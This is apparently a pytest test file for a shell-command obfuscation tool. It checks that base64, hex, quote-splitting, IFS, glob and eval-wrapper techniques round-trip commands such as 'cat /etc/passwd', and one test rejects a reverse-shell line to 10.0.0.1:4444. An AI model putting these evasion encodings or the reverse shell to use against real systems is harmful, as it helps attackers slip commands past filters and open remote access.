from __future__ import annotations

import base64
import gzip
import re
import shutil
import subprocess
from urllib.parse import unquote

import pytest

from bash_evasiv_tui.constants import PHP_INCREMENT_CATEGORY
from bash_evasiv_tui.obfuscators.base import ObfuscationError
from bash_evasiv_tui.registry import Registry


def _decode_echo_pipeline(output: str) -> str:
    match = re.fullmatch(r"echo ([A-Za-z0-9+/=]+)\|base64 -d\|bash", output)
    assert match, output
    return base64.b64decode(match.group(1)).decode("utf-8")


def _parse_b64_chunks(output: str) -> str:
    match = re.fullmatch(
        r"((?:_b\d+=[A-Za-z0-9+/=]+; )+)_b\d+=[A-Za-z0-9+/=]+; echo ((?:\$_b\d+)+)\|base64 -d\|bash",
        output,
    )
    assert match, output
    chunks = re.findall(r"_b\d+=([A-Za-z0-9+/=]+)", output.split("; echo ", 1)[0])
    return base64.b64decode("".join(chunks)).decode("utf-8")


def _decode_ansi_tokens(output: str, encoding: str) -> str:
    tokens = re.findall(r"\$'((?:\\[0-9a-fA-FxuU]+|[^'])*)'", output)
    assert tokens, output
    decoded: list[str] = []
    for token in tokens:
        if encoding == "octal":
            raw = bytes(int(value, 8) for value in re.findall(r"\\([0-7]{3})", token))
            decoded.append(raw.decode("utf-8"))
        elif encoding == "hex":
            raw = bytes(int(value, 16) for value in re.findall(r"\\x([0-9a-fA-F]{2})", token))
            decoded.append(raw.decode("utf-8"))
        else:
            pieces = []
            for escape, value in re.findall(r"\\([uU])([0-9a-fA-F]+)", token):
                pieces.append(chr(int(value, 16)))
            decoded.append("".join(pieces))
    return " ".join(decoded)


def _decode_printf(output: str) -> str:
    match = re.fullmatch(r"printf '%b' \"((?:\\0[0-7]{3})+)\"\|bash", output)
    assert match, output
    raw = bytes(int(value, 8) for value in re.findall(r"\\0([0-7]{3})", match.group(1)))
    return raw.decode("utf-8")


@pytest.mark.parametrize(
    "command",
    ["cat /etc/passwd", "echo 'hello world' && printf '%s\\n' done", "x=$(id); echo $x"],
)
def test_base64_family_decodes_to_original(registry: Registry, command: str) -> None:
    assert _decode_echo_pipeline(registry.get("b64_basic").obfuscate(command)) == command

    double = registry.get("b64_double").obfuscate(command)
    match = re.fullmatch(r"echo ([A-Za-z0-9+/=]+)\|base64 -d\|base64 -d\|bash", double)
    assert match
    decoded_once = base64.b64decode(match.group(1)).decode("ascii")
    assert base64.b64decode(decoded_once).decode("utf-8") == command

    urlsafe = registry.get("b64_urlsafe").obfuscate(command)
    match = re.fullmatch(
        r"echo ([A-Za-z0-9_\-=]+)\|tr '_-' '/\+'\|base64 -d\|bash", urlsafe
    )
    assert match
    assert base64.urlsafe_b64decode(match.group(1)).decode("utf-8") == command

    gz = registry.get("gzip_b64").obfuscate(command)
    match = re.fullmatch(
        r"echo ([A-Za-z0-9+/=]+)\|base64 -d\|gzip -d\|bash", gz
    )
    assert match
    assert gzip.decompress(base64.b64decode(match.group(1))).decode("utf-8") == command

    b64_var = registry.get("b64_var_chunks").obfuscate(command)
    assert _parse_b64_chunks(b64_var) == command


@pytest.mark.parametrize(
    "command",
    ["cat /etc/passwd", "echo 'hello world' && printf '%s\\n' done"],
)
def test_binary_text_encoders(registry: Registry, command: str) -> None:
    b32 = registry.get("b32_basic").obfuscate(command)
    match = re.fullmatch(r"echo ([A-Z2-7=]+)\|base32 -d\|bash", b32)
    assert match
    assert base64.b32decode(match.group(1)).decode("utf-8") == command

    hexed = registry.get("hex_xxd").obfuscate(command)
    match = re.fullmatch(r"echo ([0-9a-f]+)\|xxd -r -p\|bash", hexed)
    assert match
    assert bytes.fromhex(match.group(1)).decode("utf-8") == command

    printf = registry.get("printf_bytes").obfuscate(command)
    assert _decode_printf(printf) == command


def test_rev_base64_decodes_only_single_line_ascii(registry: Registry) -> None:
    command = "cat /etc/passwd"
    output = registry.get("rev_b64").obfuscate(command)
    match = re.fullmatch(r"echo ([A-Za-z0-9+/=]+)\|base64 -d\|rev\|bash", output)
    assert match
    assert base64.b64decode(match.group(1)).decode()[::-1] == command
    with pytest.raises(ObfuscationError):
        registry.get("rev_b64").obfuscate("echo one\necho two")
    with pytest.raises(ObfuscationError):
        registry.get("rev_b64").obfuscate("echo 你好")


def test_ansi_c_encodings_reconstruct_tokens(registry: Registry) -> None:
    command = "cat /etc/passwd"
    assert _decode_ansi_tokens(registry.get("ansi_octal").obfuscate(command), "octal") == command
    assert _decode_ansi_tokens(registry.get("ansi_hex").obfuscate(command), "hex") == command
    assert _decode_ansi_tokens(registry.get("ansi_unicode").obfuscate(command), "unicode") == command
    assert registry.get("ansi_octal").obfuscate(command).startswith("$'\\143\\141\\164'")
    assert registry.get("ansi_hex").obfuscate(command).startswith("$'\\x63\\x61\\x74'")


def test_quote_splitting_keeps_semantics(registry: Registry) -> None:
    expected = "c'a't /e't'c/p'a's's'w'd'"
    assert registry.get("quote_single").obfuscate("cat /etc/passwd") == expected
    for quote in ("quote_single", "quote_double", "quote_mixed", "quote_empty", "quote_wrap"):
        output = registry.get(quote).obfuscate("cat /etc/passwd")
        unquoted = output.replace("'", "").replace('"', "")
        assert unquoted == "cat /etc/passwd", (quote, output)


def test_acceptance_two_step_quote_and_ifs(registry: Registry, pipeline) -> None:
    result = pipeline.run(
        "cat /etc/passwd", ["quote_single", "space_ifs_braces"], registry
    )
    assert result.ok
    assert result.final == "c'a't${IFS}/e't'c/p'a's's'w'd'"
    restored = result.final.replace("'", "").replace("${IFS}", " ")
    assert restored == "cat /etc/passwd"
    assert len(result.steps) == 2
    assert result.steps[0].after == "c'a't /e't'c/p'a's's'w'd'"
    assert result.steps[1].before == result.steps[0].after


def test_ifs_space_variants_are_space_free_and_equivalent(registry: Registry) -> None:
    commands = ["cat /etc/passwd", "echo alpha beta", "echo one; echo two"]
    for technique_id in (
        "space_ifs_braces",
        "space_ifs_dollar9",
        "space_tab_ansi",
        "space_newline_ansi",
        "brace_expand",
    ):
        instance = registry.get(technique_id)
        assert instance is not None
        for command in commands:
            output = instance.obfuscate(command)
            assert " " not in output, (technique_id, output)
    # The tab/newline variants must use ${IFS}, because "$IFSalpha" would be
    # parsed as a different variable name and silently drop arguments.
    assert "${IFS}" in registry.get("space_tab_ansi").obfuscate("echo alpha beta")
    assert "${IFS}" in registry.get("space_newline_ansi").obfuscate("echo alpha beta")


def test_space_redirect_and_xargs_target_reader(registry: Registry) -> None:
    assert registry.get("space_redirect").obfuscate("cat /etc/passwd") == "cat</etc/passwd"
    assert " " not in registry.get("space_redirect").obfuscate("cat /etc/passwd")
    xargs = registry.get("space_xargs").obfuscate("cat /etc/passwd")
    assert " " not in xargs
    assert "xargs" in xargs and "/etc/passwd" in xargs and "printf" in xargs
    with pytest.raises(ObfuscationError):
        registry.get("space_redirect").obfuscate("ls -la /tmp")
    with pytest.raises(ObfuscationError):
        registry.get("space_xargs").obfuscate("echo 'a b'")


def test_assignment_prefix_spaces_are_preserved(registry: Registry) -> None:
    command = "FOO=bar sh -c 'echo $FOO'"
    for technique_id in (
        "space_ifs_braces",
        "space_ifs_dollar9",
        "space_tab_ansi",
        "space_newline_ansi",
    ):
        output = registry.get(technique_id).obfuscate(command)
        assert output.startswith("FOO=bar ") or "FOO=bar " in output, (technique_id, output)


def test_wildcards_have_expected_patterns(registry: Registry) -> None:
    assert registry.get("glob_qmark").obfuscate("cat /etc/passwd") == "cat /etc/pass?d"
    assert registry.get("glob_star").obfuscate("cat /etc/passwd") == "cat /etc/pass*"
    assert registry.get("glob_class").obfuscate("cat /etc/passwd") == "cat /etc/pass[w]d"
    assert registry.get("glob_range").obfuscate("cat /etc/passwd") == "cat /etc/pass[a-z]d"
    assert registry.get("glob_negclass").obfuscate("cat /etc/passwd") == "cat /etc/pass[!x]d"
    assert registry.get("glob_path_combo").obfuscate("cat /etc/passwd") == "cat /e?c/pass*"
    assert registry.get("brace_expand").obfuscate("cat /etc/passwd") == "{cat,/etc/passwd}"
    # Command names are not globbed: the shell does not use PATH lookup for
    # patterns, and /dev/tcp is a virtual path that cannot be globbed.
    with pytest.raises(ObfuscationError):
        registry.get("glob_qmark").obfuscate("whoami")
    with pytest.raises(ObfuscationError):
        registry.get("glob_qmark").obfuscate("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")


def test_variable_techniques(registry: Registry) -> None:
    assert registry.get("var_unset").obfuscate("cat /etc/passwd") == "cat$u /etc$u/passwd$u"
    assert registry.get("var_at_empty").obfuscate("cat /etc/passwd").startswith("c$@at ")
    assert registry.get("var_star_empty").obfuscate("cat /etc/passwd").startswith("c$*at ")
    assert registry.get("var_brace_empty").obfuscate("cat /etc/passwd").startswith("c${x}at ")
    assert (
        registry.get("var_slice_path").obfuscate("cat /etc/passwd")
        == "cat ${HOME:0:1}etc${HOME:0:1}passwd"
    )
    assert registry.get("var_pwd_parent").obfuscate("cat /etc/passwd") == "cat $PWD/../etc/passwd"
    assert registry.get("var_concat_command").obfuscate("cat /etc/passwd") == "_ev_cmd=cat;$_ev_cmd /etc/passwd"
    assert (
        registry.get("var_string_concat").obfuscate("cat /etc/passwd")
        == "_ev_a=ca;_ev_b=t;$_ev_a$_ev_b /etc/passwd"
    )
    array = registry.get("var_array_printf").obfuscate("cat /etc/passwd")
    assert array.startswith("_ev_arr=(c a t);")
    assert "${_ev_arr[@]}" in array


def test_backslash_and_line_continuation(registry: Registry) -> None:
    escaped = registry.get("backslash_escape").obfuscate("cat /etc/passwd")
    assert escaped.replace("\\", "") == "cat /etc/passwd"
    assert registry.get("line_continuation").obfuscate("cat /etc/passwd").replace("\\\n", "") == "cat /etc/passwd"
    assert registry.get("line_continuation_every").obfuscate("cat /etc/passwd").replace("\\\n", "") == "cat /etc/passwd"


def test_runtime_transform_techniques(registry: Registry) -> None:
    cat = registry.get("tr_case_herestring").obfuscate("cat /etc/passwd")
    assert cat.startswith("$(tr 'A-Z' 'a-z'<<<'CAT') ")
    assert registry.get("tr_case_pipe").obfuscate("cat /etc/passwd").startswith("$(echo CAT|tr 'A-Z' 'a-z') ")
    assert registry.get("tr_delete_chars").obfuscate("cat /etc/passwd").startswith("$(echo cXaXt|tr -d X) ")
    assert registry.get("rev_herestring").obfuscate("cat /etc/passwd").startswith("$(rev<<<'tac') ")
    assert registry.get("sed_replace").obfuscate("cat /etc/passwd").startswith("$(echo cXt|sed s/X/a/g) ")
    assert registry.get("awk_construct").obfuscate("cat /etc/passwd").startswith("$(awk 'BEGIN{print \"cat\"}') ")
    assert registry.get("cut_concat").obfuscate("cat /etc/passwd").startswith("$(echo c-a-t|cut -d'-' -f1-|tr -d '-') ")
    assert registry.get("b64_local_cmd").obfuscate("cat /etc/passwd").startswith("$(echo Y2F0|base64 -d) ")
    assert registry.get("printf_format").obfuscate("cat /etc/passwd").startswith("$(printf %s%s%s c a t) ")


def test_execution_wrappers(registry: Registry) -> None:
    assert registry.get("bash_c_wrap").obfuscate("cat /etc/passwd") == "bash -c 'cat /etc/passwd'"
    assert registry.get("sh_c_wrap").obfuscate("cat /etc/passwd") == "sh -c 'cat /etc/passwd'"
    assert registry.get("eval_wrap").obfuscate("cat /etc/passwd") == "eval 'cat /etc/passwd'"
    assert registry.get("command_prefix").obfuscate("cat /etc/passwd") == "command cat /etc/passwd"
    assert registry.get("env_prefix").obfuscate("cat /etc/passwd") == "env cat /etc/passwd"
    assert registry.get("builtin_prefix").obfuscate("echo hi") == "builtin echo hi"
    assert registry.get("cd_root_relative").obfuscate("cat /etc/passwd") == "(cd /;cat etc/passwd)"
    assert registry.get("cd_split_path").obfuscate("cat /etc/passwd") == "(cd /etc;cat passwd)"
    assert registry.get("path_basename").obfuscate("/usr/bin/cat /etc/passwd") == "cat /etc/passwd"
    assert registry.get("abs_path_wildcard").obfuscate("/usr/bin/cat /etc/passwd") == "/usr/bin/c?t /etc/passwd"
    assert registry.get("bash_process_sub").obfuscate("cat /etc/passwd") == "bash <(printf '%s\\n' 'cat /etc/passwd')"
    assert "cat /etc/passwd" in registry.get("heredoc_bash").obfuscate("cat /etc/passwd")
    with pytest.raises(ObfuscationError):
        registry.get("builtin_prefix").obfuscate("cat /etc/passwd")


def test_separator_techniques(registry: Registry) -> None:
    command = "cat /etc/passwd; whoami"
    assert registry.get("semicolon_to_newline").obfuscate(command) == "cat /etc/passwd\nwhoami"
    assert registry.get("separator_to_and").obfuscate(command) == "cat /etc/passwd&&whoami"
    assert registry.get("separator_to_or").obfuscate(command) == "cat /etc/passwd||whoami"
    assert registry.get("pipe_separator").obfuscate(command) == "cat /etc/passwd|whoami"
    assert registry.get("newline_to_semicolon").obfuscate("one\ntwo") == "one;two"
    assert registry.get("subshell_wrap").obfuscate("cat /etc/passwd") == "(cat /etc/passwd)"
    assert registry.get("brace_group_wrap").obfuscate("cat /etc/passwd") == "{ cat /etc/passwd; }"
    assert registry.get("background_wrap").obfuscate("cat /etc/passwd") == "cat /etc/passwd&"


def test_shell_compatibility_warnings_are_declared(registry: Registry) -> None:
    dash_incompatible = {
        "rev_herestring",
        "ansi_unicode",
        "bash_process_sub",
        "source_process_sub",
        "brace_expand",
        "space_tab_ansi",
        "var_array_printf",
    }
    for technique_id in dash_incompatible:
        assert "dash" not in registry.get(technique_id).shell_compatibility, technique_id
    for technique_id in ("quote_single", "b64_basic", "bash_c_wrap"):
        assert "dash" in registry.get(technique_id).shell_compatibility, technique_id


def test_bash_syntax_of_examples_and_reachable_outputs(registry: Registry) -> None:
    bash = shutil.which("bash")
    if bash is None:
        pytest.skip("bash not available")
    for instance in registry.obfuscators:
        if instance.category == PHP_INCREMENT_CATEGORY:
            # PHP payloads are syntax-checked with `php -l` in test_php_increment.py.
            continue
        example = registry.get_example(instance)
        result = subprocess.run(
            [bash, "-n"], input=example + "\n", text=True, capture_output=True, timeout=10
        )
        assert result.returncode == 0, f"{instance.id}: {example!r}\n{result.stderr}"
    for instance in registry.obfuscators:
        if instance.category == PHP_INCREMENT_CATEGORY:
            continue
        for command in ("cat /etc/passwd", "echo alpha beta", "echo one; echo two"):
            try:
                output = instance.obfuscate(command)
            except ObfuscationError:
                continue
            result = subprocess.run(
                [bash, "-n"], input=output + "\n", text=True, capture_output=True, timeout=10
            )
            assert result.returncode == 0, f"{instance.id} on {command!r}: {output!r}\n{result.stderr}"


def test_no_generated_command_is_executed_by_the_package() -> None:
    from pathlib import Path

    root = Path(__file__).resolve().parents[1] / "bash_evasiv_tui"
    forbidden_imports = re.compile(
        r"^\s*(?:import|from)\s+(?:subprocess|requests|httpx|urllib|socket|http\.client|pty)\b",
        re.MULTILINE,
    )
    forbidden_calls = re.compile(r"\bos\.(?:system|popen|exec[lv])\s*\(")
    for path in root.rglob("*.py"):
        source = path.read_text(encoding="utf-8")
        assert not forbidden_imports.search(source), path
        assert not forbidden_calls.search(source), path

def test_reverse_url_encoding_roundtrip(registry: Registry) -> None:
    from bash_evasiv_tui.obfuscators.encoding import url_percent_encode

    instance = registry.get("url_rev")
    assert instance is not None
    assert "url_reverse" in {strategy.id for strategy in registry.strategies}
    assert instance.shell_compatibility == ["bash", "zsh"]
    for command in (
        "cat /etc/passwd",
        "echo 'hello world' && printf '%s\\n' done",
        "printf 'x=%s\\n' \"hi there\"",
        "echo hi-",
    ):
        assert url_percent_encode(command) == "".join(
            char if char.isalnum() or char in "-._~" else f"%{ord(char):02X}"
            for char in command
        )
        output = instance.obfuscate(command)
        prefix = 'printf %b "$(printf %s '
        assert output.startswith(prefix)
        body = output[len(prefix) :]
        reversed_encoded, separator, suffix = body.partition("|rev|")
        assert separator
        assert suffix == "sed 's/%/\\\\x/g')\"|bash"
        assert unquote(reversed_encoded[::-1]) == command
        assert reversed_encoded == url_percent_encode(command)[::-1]
    with pytest.raises(ObfuscationError):
        instance.obfuscate("   ")
